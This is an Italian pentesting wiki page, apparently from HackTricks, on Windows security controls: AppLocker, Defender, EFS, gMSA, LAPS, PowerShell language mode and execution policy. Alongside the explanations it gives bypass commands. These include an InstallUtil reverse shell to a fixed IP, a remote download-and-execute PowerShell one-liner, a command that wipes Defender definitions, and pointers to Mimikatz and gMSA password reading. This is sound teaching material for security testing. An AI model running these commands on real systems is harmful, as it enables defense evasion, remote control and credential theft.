# <span class="translation-source-anchor" id="windows-security-controls"></span>Controlli di sicurezza di Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Criteri di AppLocker

Una whitelist delle applicazioni è un elenco di applicazioni software o file eseguibili approvati, che possono essere presenti ed eseguiti su un sistema. L'obiettivo è proteggere l'ambiente da malware dannoso e software non approvato che non soddisfa le specifiche esigenze aziendali di un'organizzazione.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) è la **soluzione Microsoft per la whitelist delle applicazioni** e consente agli amministratori di sistema di controllare **quali applicazioni e file possono essere eseguiti dagli utenti**. Offre un **controllo granulare** su file eseguibili, script, file di Windows Installer, DLL, app pacchettizzate e programmi di installazione di app pacchettizzate.\
È comune che le organizzazioni **blocchino cmd.exe e PowerShell.exe** e l'accesso in scrittura a determinate directory, **ma è possibile aggirare tutte queste misure**.

### <span class="translation-source-anchor" id="check"></span>Verifica

Verificare quali file/estensioni sono inseriti nella blacklist/whitelist:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` valuta i file candidati per una specifica identità rispetto a un criterio AppLocker. Testare l'account il cui token eseguirà il payload, perché le regole possono riguardare utenti o gruppi; anche `Get-AppLockerFileInformation` è utile per esaminare il percorso, l'hash e i metadati dell'autore su cui possono basarsi le regole.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Prima di considerare un risultato di test che indica un diniego come un blocco effettivo, verificare la **modalità di applicazione effettiva di quella raccolta di regole** e il servizio Identità applicazione. `AuditOnly` valuta le regole, ma consente comunque l'esecuzione, mentre `NotConfigured` non equivale a disabilitato se la raccolta contiene regole.<sup>[[7]](#references)</sup> Un servizio `AppIDSvc` arrestato impedisce l'applicazione dei criteri AppLocker.<sup>[[9]](#references)</sup> Questi controlli permettono di distinguere un effettivo aggiramento da un criterio che non ha mai bloccato il file.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Per un test di esecuzione controllato, confrontare il registro eventi di AppLocker: **8003/8006** indicano che il file EXE/DLL o lo script/MSI sarebbe stato bloccato in modalità di controllo; **8004/8007** indicano che è stato effettivamente bloccato. Testare lo stesso tipo di file e la stessa identità previsti dal percorso di esecuzione.<sup>[[8]](#references)</sup>

Questo percorso del Registro di sistema contiene le configurazioni e i criteri applicati da AppLocker e consente di esaminare l'insieme attuale di regole applicate nel sistema:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Elusione

- **Cartelle scrivibili** utili per aggirare i criteri AppLocker: se AppLocker consente di eseguire qualsiasi elemento all'interno di `C:\Windows\System32` o `C:\Windows`, esistono **cartelle scrivibili** che è possibile usare per **aggirare il criterio**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Anche i binari [**"LOLBAS"**](https://lolbas-project.github.io/) comunemente **considerati attendibili** possono essere utili per aggirare AppLocker.
- **È possibile aggirare anche regole scritte male**
  - Ad esempio, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, è possibile creare una **cartella denominata `allowed`** ovunque; sarà consentita.
  - Le organizzazioni spesso si concentrano anche sul **blocco dell'eseguibile `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, ma dimenticano le **altre** [**posizioni degli eseguibili di PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), come `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` o `PowerShell_ISE.exe`.
- **L'applicazione dei criteri alle DLL è abilitata molto raramente** , a causa del carico aggiuntivo che può comportare per il sistema e della quantità di test necessari per assicurarsi che nulla smetta di funzionare. Pertanto, usare **le DLL come backdoor può aiutare ad aggirare AppLocker**.
- Puoi usare [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) per **eseguire codice Powershell** in qualsiasi processo e aggirare AppLocker. Per ulteriori informazioni, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Archiviazione delle credenziali

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gestione account di sicurezza (SAM)

Le credenziali locali sono presenti in questo file; le password sono sottoposte a hashing.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autorità di sicurezza locale (LSA) - LSASS

Le **credenziali** (sottoposte a hashing) vengono **salvate** nella **memoria** di questo sottosistema per consentire il Single Sign-On.\
La **LSA** amministra la **criteri di sicurezza** locali (criteri delle password, autorizzazioni degli utenti...), l'**autenticazione**, i **token di accesso**...\
La LSA sarà quella che **verificherà** le credenziali fornite nel file **SAM** (per un accesso locale) e **comunicherà** con il **controller di dominio** per autenticare un utente di dominio.

Le **credenziali** vengono **salvate** all'interno del **processo LSASS**: ticket Kerberos, hash NT e LM, password facilmente decifrabili.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Segreti LSA

La LSA può salvare su disco alcune credenziali:

- Password dell'account computer di Active Directory (controller di dominio non raggiungibile).
- Password degli account dei servizi Windows
- Password delle attività pianificate
- Altro (password delle applicazioni IIS...)

### NTDS.dit

È il database di Active Directory. È presente solo nei controller di dominio.

## <span class="translation-source-anchor" id="defender"></span>Difensore

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) è un antivirus disponibile in Windows 10 e Windows 11 e in alcune versioni di Windows Server. **Blocca** strumenti comuni di pentesting come **`WinPEAS`**. Tuttavia, esistono modi per **aggirare queste protezioni**.

### <span class="translation-source-anchor" id="check-1"></span>Verifica

Per controllare lo **stato** di **Defender** , puoi eseguire il cmdlet PS **`Get-MpComputerStatus`** (controlla il valore di **`RealTimeProtectionEnabled`** per sapere se è attiva):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Per enumerarlo, puoi anche eseguire:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Crittografia file (EFS)

EFS protegge i file tramite crittografia, utilizzando una **chiave simmetrica** nota come **chiave di crittografia dei file (FEK)**. Questa chiave viene crittografata con la **chiave pubblica** dell'utente e archiviata nei metadati NTFS `$EFS` del file (`$LOGGED_UTILITY_STREAM`), **non** in un normale flusso di dati alternativo `$DATA`.<sup>[[10]](#references)</sup> Quando è necessario decrittografare, la **chiave privata** corrispondente del certificato digitale dell'utente sblocca la FEK. Un agente di recupero dati (DRA) configurato dispone di una copia crittografata separata della FEK nel campo di recupero dati.<sup>[[13]](#references)</sup>

Gli **scenari di decrittografia senza intervento dell'utente** includono:

- Quando i file o le cartelle vengono spostati in un file system che non supporta EFS, come [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), vengono decrittografati automaticamente.
- I file crittografati inviati in rete tramite il protocollo SMB/CIFS vengono decrittografati prima della trasmissione.

Questo metodo di crittografia consente al proprietario di accedere **in modo trasparente** ai file crittografati. Tuttavia, cambiare semplicemente la password del proprietario e accedere non consente di decrittografarli.

**Punti chiave**:

- EFS utilizza una FEK simmetrica, crittografata con la chiave pubblica dell'utente.
- Per decrittografare, si usa la chiave privata dell'utente per accedere alla FEK.
- La decrittografia automatica avviene in condizioni specifiche, ad esempio quando si copiano i file in FAT32 o li si trasmette in rete.
- Il proprietario può accedere ai file crittografati senza passaggi aggiuntivi.

### <span class="translation-source-anchor" id="check-efs-info"></span>Verificare le informazioni EFS

Non dedurre l'uso di EFS da `%APPDATA%\Microsoft\Protect`: contiene le chiavi master DPAPI utilizzate da molte funzionalità di Windows.<sup>[[19]](#references)</sup> Esaminare invece un file crittografato con `cipher /c "C:\path\file"` per elencare i certificati utente e di recupero. `cipher /e` e `cipher /d` crittografano e decrittografano i file per un'entità che dispone della chiave privata corrispondente.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Decrittografare i file EFS

Se `cipher /c` elenca un certificato di recupero e si dispone della relativa **chiave privata DRA corrispondente** in un PFX, importare il PFX nell'archivio certificati dell'utente corrente, quindi decrittografare il file.<sup>[[11]](#references)[[12]](#references)</sup> Un certificato DRA appena generato non può decrittografare i file più vecchi: la sua chiave pubblica deve essere stata inclusa al momento della crittografia del file. L'accesso tramite ACL NTFS o il semplice ripristino della password dell'account non forniscono la chiave privata necessaria.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Diventare Autorità di sistema

Questo approccio richiede che l'**utente vittima** abbia un **processo** **in esecuzione** sull'host. In tal caso, da una sessione `meterpreter` è possibile impersonare il token di processo dell'utente (`impersonate_token` da `incognito`). In alternativa, puoi `migrate` nel processo dell'utente.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Conoscere la password dell'utente

Mimikatz può importare il certificato e la chiave privata dell'utente, quindi usarli per decrittare i file protetti da EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Account del servizio gestiti di gruppo (gMSA)

Microsoft ha sviluppato gli **account del servizio gestiti di gruppo (gMSA)** per semplificare la gestione degli account di servizio nelle infrastrutture IT. A differenza dei tradizionali account di servizio, che spesso hanno attivata l'impostazione «**Password never expire**», i gMSA offrono una soluzione più sicura e gestibile:

- **Gestione automatica delle password**: i gMSA utilizzano una password complessa di 240 byte, che normalmente viene modificata ogni 30 giorni. I controller di dominio la derivano usando il materiale della chiave KDS, eliminando la necessità di aggiornare manualmente la password.<sup>[[16]](#references)[[20]](#references)</sup>
- **Sicurezza avanzata**: questi account non sono soggetti a blocchi e non possono essere utilizzati per gli accessi interattivi, il che ne aumenta la sicurezza.
- **Supporto di più host**: i gMSA possono essere condivisi tra più host, risultando ideali per i servizi eseguiti su più server.
- **Supporto per le attività pianificate**: a differenza degli account di servizio gestiti, i gMSA supportano l'esecuzione di attività pianificate.
- **Gestione semplificata degli SPN**: il sistema aggiorna automaticamente il Service Principal Name (SPN) quando cambiano i dettagli sAMaccount o il nome DNS del computer, semplificando la gestione degli SPN.

Un controller di dominio costruisce in lettura l'attributo LDAP _**msDS-ManagedPassword**_ a partire dal materiale della password derivato da KDS; il valore non è una password memorizzata in modo indipendente. Normalmente cambia ogni 30 giorni.<sup>[[20]](#references)</sup> Il valore restituito [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **non è una password crittografata**: il campo `CurrentPassword` contiene la password in testo semplice.<sup>[[14]](#references)</sup> L'accesso viene verificato rispetto a `msDS-GroupMSAMembership`, quindi rientra nell'ambito qualsiasi entità a cui sono stati concessi i diritti di recupero, non solo gli amministratori o gli host dei servizi.<sup>[[15]](#references)</sup> La connessione LDAP deve garantire la riservatezza, ad esempio tramite LDAPS o sealing SASL.<sup>[[20]](#references)</sup>

Per la derivazione offline della password dopo l'esposizione della chiave radice KDS, vedere [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Puoi leggere questa password con [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Trovi maggiori informazioni in questo post**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Inoltre, consulta questa [pagina web](https://cube0x0.github.io/Relaying-for-gMSA/) su come eseguire un **attacco NTLM relay** per **leggere** la **password** del **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Durante l'enumerazione, distingui **Microsoft LAPS legacy** dall'implementazione nativa di **Windows LAPS** . Windows LAPS è stato distribuito con gli aggiornamenti di Windows dell'11 aprile 2023 e può eseguire il backup della password di un amministratore locale gestita in **Windows Server Active Directory** o **Microsoft Entra ID**. Nelle distribuzioni basate su AD può inoltre crittografare le password, conservare la cronologia delle password crittografate e gestire la password DSRM di un controller di dominio. Il pacchetto MSI legacy scaricabile è deprecato nelle versioni più recenti di Windows, anche se Windows LAPS può funzionare in modalità di emulazione legacy.<sup>[[6]](#references)</sup>

Poiché Microsoft LAPS legacy e Windows LAPS sono implementazioni separate, individua quale delle due è distribuita prima di applicare attacchi specifici per attributo o cmdlet. La pagina collegata illustra individuazione, enumerazione degli ACL, recupero, manipolazione della scadenza e ripristino offline, senza duplicare qui tali procedure.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Modalità linguaggio vincolato di PS

La [**Modalità linguaggio vincolato**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) di PowerShell **limita molte delle funzionalità** necessarie per usare PowerShell in modo efficace, ad esempio bloccando gli oggetti COM e consentendo solo i tipi .NET approvati, i flussi di lavoro basati su XAML, le classi PowerShell e altro ancora.

### <span class="translation-source-anchor" id="check-2"></span>**Verifica**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Elusione

`powershell.exe -Version 2` era un downgrade legacy disponibile solo negli host con il motore PowerShell 2 facoltativo installato. Non è più incluso nelle versioni aggiornate di Windows 11 24H2 o Windows Server 2025; non considerarlo un metodo attuale per aggirare il CLM.<sup>[[17]](#references)</sup> Con il controllo delle applicazioni, PowerShell esegue il codice non attendibile in modalità linguaggio vincolato, mentre gli script considerati attendibili dai criteri possono essere eseguiti in modalità linguaggio completo.<sup>[[18]](#references)</sup>

Per le configurazioni meno recenti, puoi usare [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Per compilarlo potrebbe essere necessario** **fare** _**Aggiungi riferimento**_ -> _Sfoglia_ ->_Sfoglia_ -> aggiungere `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` e **modificare il progetto in .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Aggiramento diretto:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Puoi usare [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) per **eseguire codice PowerShell** in qualsiasi processo e aggirare la modalità vincolata. Per maggiori informazioni, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Criteri di esecuzione PS

Per impostazione predefinita è impostato su **restricted.** Modi principali per aggirare questo criterio:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Puoi trovare altro [qui](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfaccia del provider di supporto alla sicurezza (SSPI)

È l'API che può essere usata per autenticare gli utenti.

La SSPI ha il compito di individuare il protocollo adeguato per due macchine che intendono comunicare. Il metodo preferito è Kerberos. La SSPI negozierà quindi quale protocollo di autenticazione verrà usato; questi protocolli di autenticazione sono chiamati Security Support Provider (SSP), si trovano all'interno di ciascun computer Windows sotto forma di DLL ed entrambi i computer devono supportare lo stesso protocollo per poter comunicare.

### <span class="translation-source-anchor" id="main-ssps"></span>SSP principali

- **Kerberos**: quello preferito
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** e **NTLMv2**: per motivi di compatibilità
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: server Web e LDAP, password sotto forma di hash MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL e TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: viene usato per negoziare il protocollo da utilizzare (Kerberos o NTLM; Kerberos è quello predefinito)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>La negoziazione può offrire diversi metodi oppure uno solo.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Controllo dell'account utente

[Il controllo dell'account utente (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) è una funzionalità che consente di **richiedere il consenso per le attività con privilegi elevati**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Eludere AppLocker e la modalità del linguaggio vincolato di PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Come decrittografare i file EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Relaying per gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 modi per eludere i criteri di esecuzione di PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Usare i cmdlet di Windows PowerShell di AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Panoramica di Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Utilizzo delle regole di AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Uso del Visualizzatore eventi con AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Processi e interazioni di AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Flussi di file (file system locali)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Comando Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Comando Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Backup della chiave privata dell'agente di ripristino EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Attributo ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Account di servizio gestiti di gruppo sicuri](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Funzionalità rimosse da Windows client](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Usare App Control per proteggere PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Evento 4693 e chiavi master DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Struttura di msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
